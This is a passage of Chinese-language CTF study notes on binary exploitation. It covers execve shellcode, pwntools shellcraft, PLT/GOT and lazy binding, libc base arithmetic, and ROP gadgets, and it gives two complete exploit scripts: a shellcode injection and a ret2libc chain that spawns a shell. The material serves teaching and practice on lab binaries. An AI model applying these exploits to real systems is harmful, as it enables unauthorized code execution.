常用系统调用号（**一定要背几个**）：

| 号 | 名称 | 作用 |
|---|---|---|
| 0 | `read` | 读 |
| 1 | `write` | 写 |
| 2 | `open` | 打开文件 |
| **59** | **`execve`** | **执行程序** |
| 60 | `exit` | 退出 |
| 257 | `openat` | 打开文件（现代版） |

### 6. 手写一个 `execve("/bin/sh", NULL, NULL)`

```c
execve("/bin/sh", NULL, NULL);
```

对应：

| 寄存器 | 值 |
|---|---|
| `rax` | 59 |
| `rdi` | 指向 `"/bin/sh"` 的地址 |
| `rsi` | 0（argv） |
| `rdx` | 0（envp） |

手写汇编：

```asm
xor  rdx, rdx                 ; rdx = 0
mov  rbx, 0x68732f6e69622f    ; "hs/nib/" ← 注意小端序，实际是 "/bin/sh"
push rbx
mov  rdi, rsp                 ; rdi = 指向 "/bin/sh" 的指针
push rdx
push rdi                      ; 构造 argv（可选）
mov  rsi, rsp
xor  rax, rax
mov  al, 59                   ; rax = 59 = execve
syscall
```

**这个字节序列很容易写错，所以实际我们都用 pwntools 生成。**

### 7. `shellcraft` 与 `context.arch`

```python
>>> from pwn import *
>>> context.arch = 'amd64'          # ★ 必须先设！
>>> sc = asm(shellcraft.sh())
>>> len(sc)
48
>>> print(disasm(sc))
   0:   6a 68                        push   0x68
   2:   48 b8 2f 62 69 6e 2f 73 68 00  movabs rax, 0x68732f6e69622f
   ...
  2b:   0f 05                        syscall
```

**`context.arch` 决定生成哪个架构的指令。** 忘了设，默认是 `i386`，
生成出来的是 **32 位 shellcode**——扔到 64 位进程里，前几个字节就会被解释成完全不同的指令，
必然崩。这是新手非常常见的错误，而且报错信息（SIGSEGV）完全不提架构不对。

**验证方法**：`len(asm(shellcraft.sh()))`。
64 位约 48 字节；32 位约 23~26 字节。**长度明显偏小，就是架构设错了。**

### 8. 本题的完整攻击链

```
mmap 一页 RW 内存  →  地址存在栈上
      ↓
scanf 读菜单      →  送 "4"
      ↓
mprotect(addr, 0x1000, 7)   →  这一页变成 rwx
      ↓
read(0, addr, 0x1000)       →  我们的 shellcode 写进这一页
      ↓
call addr                    →  CPU 跳到这一页执行 shellcode
      ↓
execve("/bin/sh")
```

**这题的精髓**：程序主动把 `RWX` 内存和「跳过去执行」两个条件都准备好了，
只差你把 shellcode 填进去。现实里 RWX 内存是安全大忌（JIT 除外），
这也是为什么现代系统默认禁止 W^X。

## EXP

```python
from pwn import *
context(arch='amd64', os='linux', log_level='info')   # ★ 架构必须设对

io = process("./pwn")

io.sendlineafter(b"Choose wisely!", b"4")             # ① 选 4 → prot = 7 (rwx)
io.recvuntil(b"permissions of the shellcode area.")   # ② 等 mprotect 生效

sc = asm(shellcraft.sh())                             # ③ 生成 shellcode
log.info(f"shellcode len = {len(sc)}")                #    64 位约 48 字节
io.send(sc)                                            # ④ 程序会 call addr

io.interactive()
```

> 锚点用 `Choose wisely!`，不是 `>`——这题没有 `>` 提示符。
> `recvuntil` 一定要等到 mprotect 之后的那句话，否则 shellcode 的字节可能被提前吃掉一部分。

---

# 3 认识libc

## 知识点

- 静态链接 vs 动态链接
- **PLT / GOT / 延迟绑定**（本题核心机制）
- 为什么 GOT 里存的是 libc 地址
- ASLR 与 libc 的随机加载
- **`libc 基址 + 函数偏移 = 函数真实地址`**（ret2libc 的基石）
- 怎么从 `libc.so.6` 里读符号偏移
- ROP：`pop rdi; ret` 的作用
- 为什么还要一个 `ret` 对齐
- 页对齐校验

## IDA 反编译

`main`：

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  setup();                                    // 只有 setvbuf

  puts("The Oracle speaks...");
  puts("There is no system function in the .text segment.");

  printf("A gift of forbidden knowledge, the location of 'printf': %p\n", printf);
  //                                                                    ^^^^^^
  //    IDA 这里显示的是 printf，实际读的是 printf 的 GOT 表项（一个指针）

  vuln();
  return 0;
}
```

`vuln`：

```c
ssize_t vuln()
{
  char buf[64];  // [rsp+0h] [rbp-40h] BYREF

  puts("Now, show me what you can do with this knowledge:");
  printf("> ");
  return read(0, buf, 0x100u);     // ★ 64 字节缓冲区，读 256 字节
}
```

偏移：`0x40 + 8 = 72`。

## 前置知识（重点）

### 1. 静态链接 vs 动态链接

| | 静态链接 | 动态链接 |
|---|---|---|
| 库代码在哪 | **复制进**可执行文件 | 运行时从 `.so` 加载 |
| 文件大小 | 大（几 MB） | 小（几十 KB） |
| 内存占用 | 每个进程一份 | **多个进程共享同一份** |
| 升级库 | 要重新编译 | 换个 `.so` 就行 |
| 地址 | 编译期确定 | **运行时才定** |

本题是动态链接：程序文件里**没有** `printf` 的实现，只有一个「跳板」。
判定方法：

```bash
ldd ./pwn
#  linux-vdso.so.1
#  libc.so.6 => /lib/x86_64-linux-gnu/libc.so.6
```

### 2. ★ PLT 与 GOT（本题的核心）

程序调用 `printf` 时，实际经历三个阶段。先看两个表：

- **PLT**（Procedure Linkage Table，过程链接表）：在**程序**里，是一小段桩代码
- **GOT**（Global Offset Table，全局偏移表）：在**程序**里，是一张**指针数组**

`printf@plt` 长这样：

```asm
0x401060 <printf@plt>:
   401060:  endbr64
   401064:  bnd jmp QWORD PTR [rip+0x2f85]   ; → jmp [0x403ff0]   ← 跳 GOT 里存的地址
   40106b:  nop DWORD PTR [rax+rax*1+0x0]
```

也就是说：**`call printf@plt` 本质是 `call [GOT[printf]]`。**

那 GOT 里到底存什么？分两个阶段：

**第一次调用（延迟绑定前）**：

```
GOT[printf] = 0x401066   ← 指向 printf@plt+6（下一句指令）
```

此时 `jmp [GOT]` 会走回 PLT，把控制权交给动态链接器 `_dl_runtime_resolve`，
由它去 libc 里**找到真正的 printf 地址**，**写回 GOT**，然后再跳过去。

**第二次及以后（已绑定）**：

```
GOT[printf] = 0x7fdb316606f0   ← libc 里 printf 的真实地址
```

这个机制叫 **延迟绑定（lazy binding）**，目的是：**程序启动时不用解析所有函数，
用到才解析，启动更快。**

### 3. 为什么 GOT 能用来泄露 libc

因为**GOT 里存的就是 libc 里的真实地址**。而 libc 是被 ASLR 随机加载的，
所以这个地址每次运行都不同——**但它是真实的、可用的**。

```
ASLR 每次随机化 libc 的加载基址，但 libc 内部的相对布局不变

libc 基址:      0x7fdb31600000     ← 随机
printf 偏移:    +    0x606f0       ← 固定（写在 libc.so.6 文件里）
─────────────────────────────────
printf 真实地址: 0x7fdb316606f0     ← GOT 里存的就是这个
```

### 4. ★ `libc 基址 + 偏移 = 真实地址`（ret2libc 的基石）

这是整个 ret2libc 的核心公式。推一遍：

```
真实地址(printf) = libc_base + offset(printf)
                ↓  移项
libc_base        = 真实地址(printf) - offset(printf)

然后：
真实地址(system)    = libc_base + offset(system)
真实地址("/bin/sh") = libc_base + offset("/bin/sh")
```

**只要拿到任意一个函数的真实地址，就能算出所有函数的地址。**
这就是为什么「泄露一个地址」这么重要。

本题的 `gift` 就是：程序直接把 `printf` 的真实地址打印出来了，
把最难的「找泄露点」这一步省掉了，让你专注在算基址上。

### 5. 怎么从 `libc.so.6` 里读偏移

题干附了 `libc.so.6`，直接用 pwntools 读：

```python
from pwn import *
libc = ELF('./libc.so.6', checksec=False)

print(hex(libc.symbols['printf']))              # 0x606f0
print(hex(libc.symbols['system']))              # 0x50d70

# "/bin/sh" 字符串不在符号表里，要搜索
print(hex(next(libc.search(b'/bin/sh\x00'))))   # 0x1d8678
```

也可以用命令行工具交叉验证：

```bash
readelf -s libc.so.6 | grep -w printf       # 看符号表
strings -a -t x libc.so.6 | grep '/bin/sh'  # 按偏移找字符串
```

### 6. ★ 为什么 libc 版本必须匹配

不同版本的 glibc，同一个函数的偏移**完全不同**：

| glibc | `printf` 偏移 | `system` 偏移 |
|---|---|---|
| 2.31 | `0x64e10` | `0x55410` |
| 2.35 | **`0x606f0`** | **`0x50d70`** |
| 2.39 | `0x601f0` | `0x58740` |

**所以：**

- 题目给的是 2.35 的库，你就必须用 2.35 的偏移
- 本地调试时如果程序跑在别的 libc 上（比如 Kali 是 2.42），
  泄露出来的是 2.42 的地址，你用 2.35 的偏移去减 → **基址算错 → 后面全崩**

这就是为什么本地复现要用题目原版库：

```bash
patchelf --set-interpreter /path/to/ld-2.35.so \
         --set-rpath     /path/to/题目目录 \
         pwn_local
```

> **没给 libc 的题怎么办？** 可以泄露某个函数地址，取它的**低 12 位**
> （末 3 个十六进制位，因为页对齐所以不受随机化影响），
> 去 libc database（如 `libc.blukat.me`、`libc-database`）反查版本。

### 7. ROP：为什么需要 `pop rdi; ret`

`system(const char *cmd)` 的参数通过 **`rdi`** 传递。

但我们不能用 `call system`——我们只能往栈上摆地址，让 `ret` 一个接一个弹。
问题来了：**怎么让 `rdi` 变成 `"/bin/sh"` 的地址？**

答案：找一条**先把 `rdi` 从栈上弹出来**的指令序列：

```asm
pop rdi      ; rdi = [rsp]，然后 rsp += 8
ret          ; 跳到 [rsp]
```

这条就叫 gadget（小工具）。在 libc 里搜：

```bash
ROPgadget --binary libc.so.6 | grep ': pop rdi ; ret$'
# 0x000000000002a3e5 : pop rdi ; ret        (glibc 2.35)
```

于是我们的栈变成：

```
[ 72 字节填充          ]
[ ret gadget         ]  ← 对齐（见下）
[ pop rdi ; ret      ]  ← 执行后 rdi = "/bin/sh" 地址
[ &"/bin/sh"         ]  ← 被 pop 进 rdi
[ system             ]  ← ret 到这里，system(rdi)
```

### 8. 为什么还要一个 `ret` 对齐

和 `EZtext` 那题**完全同一个道理**：`system` 内部有 `movaps`，要求 16 字节对齐。

经过 72 字节填充后，`rsp` 的对齐状态和 `EZtext` 不同，所以这里也要补一个 `ret`。
在 libc 里找：

```bash
ROPgadget --binary libc.so.6 | grep ': ret$'
# 0x0000000000029139 : ret        (glibc 2.35)
```

> **经验法则**：只要是 `ret` 到 libc 函数（`system` / `printf` / `puts`…），
> **无脑加一个 `ret` gadget**。这几乎是所有 ret2libc 模板的标配。

### 9. 页对齐校验（写 exp 的好习惯）

libc 一定是按页（`0x1000`）加载的，所以：

```python
assert libc.address & 0xfff == 0
```

**算出来的基址如果不页对齐，说明一定哪里错了**（泄露值解析错、偏移用错版本、
读串了字节……）。这个断言能在你被后续一个毫无头绪的 SIGSEGV 折磨之前，
把问题扼杀在源头。

### 10. GOT 里的值怎么分辨是 libc 还是 PLT

调静态看泄露值时，看地址开头：

| 前缀 | 含义 |
|---|---|
| `0x7f...` | **libc 地址**（通常 `0x7f` 开头） |
| `0x40...` / `0x55...` | 程序自身地址（PLT stub 或 PIE 基址） |

如果泄露出来的是 `0x401066` 这种，说明**延迟绑定还没触发**，
那是 `printf@plt+6`，不是 libc 地址，减偏移会得到垃圾。
解决办法：先想办法触发一次该函数调用，再读 GOT。

### 11. 本题的完整攻击链

```
1. 程序 printf 出 printf 的真实地址
2. libc_base = leak - 0x606f0
3. 断言页对齐
4. system   = libc_base + 0x50d70
   binsh    = libc_base + 0x1d8678
   pop_rdi  = libc_base + 0x2a3e5
   ret      = libc_base + 0x29139
5. payload = 'A'*72 + ret + pop_rdi + binsh + system
6. read 读入 → leave; ret → ROP 链执行 → system("/bin/sh")
```

## EXP

```python
from pwn import *
context(arch='amd64', os='linux', log_level='info')

libc = ELF("./libc.so.6", checksec=False)   # 题目附带的 2.35
io   = process("./pwn_local")               # pwn_local 已 patchelf 到题目原版 ld

# ① 收礼物：printf 的真实地址
io.recvuntil(b"the location of 'printf': ")
leak = int(io.recvline().strip(), 16)

# ② 算 libc 基址
libc.address = leak - libc.symbols['printf']
log.success(f"printf leak = {hex(leak)}")
log.success(f"libc base   = {hex(libc.address)}")
assert libc.address & 0xfff == 0, "基址没页对齐，泄露值或偏移错了"   # ★ 自检

# ③ 从 libc 里取需要的东西
pop_rdi = libc.address + 0x2a3e5            # pop rdi ; ret
ret     = libc.address + 0x29139            # ret（16 字节对齐）
system  = libc.symbols['system']
binsh   = next(libc.search(b'/bin/sh\x00'))
log.info(f"system={hex(system)}  binsh={hex(binsh)}")

# ④ 溢出 + ROP
payload = flat(b'A'*72, ret, pop_rdi, binsh, system)
io.sendlineafter(b'> ', payload)

io.interactive()
```

> 如果本地直接跑 `./pwn`（不 patch），那就把 `libc` 换成系统库
> `ELF('/lib/x86_64-linux-gnu/libc.so.6')`，逻辑完全一样，只是偏移不同。
